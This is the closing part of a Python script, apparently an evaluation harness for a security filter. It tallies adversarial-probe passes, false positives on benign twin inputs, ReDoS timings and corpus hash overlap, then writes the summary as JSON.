    overlap = [r["id"] for r in results if r["sha256"].lower() in corpus_hashes]
    redos_max_ms = max(
        (r["elapsed_ms"] for r in results if "redos" in r["id"]),
        default=0.0,
    )

    un = os.uname()
    summary = {
        "kernel": {
            "sysname": un.sysname,
            "release": un.release,
            "version": un.version,
            "machine": un.machine,
            "python": platform.python_version(),
        },
        "counts": {
            "total_records": len(results),
            "adv_probes": len(adv_items),
            "adv_passed": adv_pass,
            "adv_failed": len(adv_items) - adv_pass,
            "benign_twins": len(twin_items),
            "twins_passed": twin_pass,
            "twins_fp": len(twin_items) - twin_pass,
            "twin_fpr_pct": round(100.0 * (len(twin_items) - twin_pass) / max(1, len(twin_items)), 2),
            "checks": len(check_items),
            "checks_passed": sum(1 for r in check_items if r["passed"]),
        },
        "corpus_sha256_count": len(corpus_hashes),
        "corpus_sha256_overlap_count": len(overlap),
        "corpus_sha256_overlap_ids": overlap,
        "redos_max_ms": round(redos_max_ms, 3),
        "total_elapsed_ms": total_ms,
        "failed_ids": [r["id"] for r in results if not r["passed"]],
    }

    payload = {"summary": summary, "results": results}
    args.output.parent.mkdir(parents=True, exist_ok=True)
    args.output.write_text(json.dumps(payload, indent=2), encoding="utf-8")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
